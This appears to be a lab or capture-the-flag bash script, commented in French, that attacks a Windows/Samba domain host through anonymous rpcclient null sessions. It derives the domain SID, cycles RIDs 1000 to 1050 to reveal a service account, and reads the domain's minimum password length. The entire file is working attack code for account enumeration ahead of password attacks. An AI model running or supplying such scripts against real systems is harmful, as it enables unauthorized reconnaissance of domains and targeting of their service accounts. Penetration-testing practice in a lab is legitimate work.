#!/bin/bash
# RID cycling : reconstruit les comptes du domaine, isole le compte de service,
# + politique de mot de passe (longueur minimale).
TARGET="files.carmichael.lab"

# 1) SID du domaine : on resout un compte connu, on retire son RID.
anyuser=$(rpcclient -U "" -N "$TARGET" -c "enumdomusers" 2>/dev/null \
  | sed -nE 's/^user:\[([^]]+)\].*/\1/p' | head -n 1)
domsid=$(rpcclient -U "" -N "$TARGET" -c "lookupnames $anyuser" 2>/dev/null \
  | grep -oE 'S-1-5-21-[0-9-]+' | head -n 1 | sed -E 's/-[0-9]+$//')

# 2) RID cycling : on balaye les RID et on resout chacun (lookupsids).
#    On garde le compte de service (prefixe svc_), deja au format DOMAIN\nom.
for rid in $(seq 1000 1050); do
  rpcclient -U "" -N "$TARGET" -c "lookupsids ${domsid}-${rid}" 2>/dev/null
done \
  | grep -oE '[A-Z0-9_]+\\svc_[A-Za-z0-9_]+' \
  | head -n 1

# 3) Longueur minimale du mot de passe (politique du domaine).
rpcclient -U "" -N "$TARGET" -c "getdompwinfo" 2>/dev/null \
  | awk -F': ' '/min_password_length/ { print $2 }'
